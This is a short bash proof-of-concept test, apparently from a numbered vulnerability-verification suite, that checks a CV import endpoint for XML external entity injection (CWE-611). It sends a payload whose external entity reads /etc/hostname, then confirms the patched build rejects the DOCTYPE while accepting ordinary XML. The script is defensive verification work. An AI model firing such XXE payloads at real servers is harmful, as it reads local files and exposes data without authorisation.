#!/usr/bin/env bash
# V04 - XXE (CWE-611). Lee un archivo local via entidad externa.
POC_ID=V04; source "$(dirname "$0")/lib.sh"
XML='<?xml version="1.0"?><!DOCTYPE cv [ <!ENTITY xxe SYSTEM "file:///etc/hostname"> ]><cv><name>&xxe;</name></cv>'
RESP="$(curl -s -X POST "$BASE/api/cv/import" -H 'Content-Type: application/xml' --data-binary "$XML")"
record "POST /api/cv/import (XXE file:///etc/hostname)" "$RESP"
LEGIT="$(curl -s -X POST "$BASE/api/cv/import" -H 'Content-Type: application/xml' --data-binary '<cv><name>Ana Ruiz</name></cv>')"
record "POST /api/cv/import (XML legitimo)" "$LEGIT"
NAME="$(echo "$RESP" | node -e "let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{try{process.stdout.write((JSON.parse(s).name||'').trim())}catch{}})")"
if [ "$TARGET" = vulnerable ]; then
  [ -n "$NAME" ] && pass "archivo local leido via XXE (name='$NAME')" || fail "la entidad externa no se resolvio"
else
  echo "$RESP" | grep -q "no permitido\|Bad Request" && echo "$LEGIT" | grep -q '"name":"Ana Ruiz"' && pass "DOCTYPE rechazado y XML legitimo OK" || fail "no se bloqueo el XXE o se rompio el XML legitimo"
fi
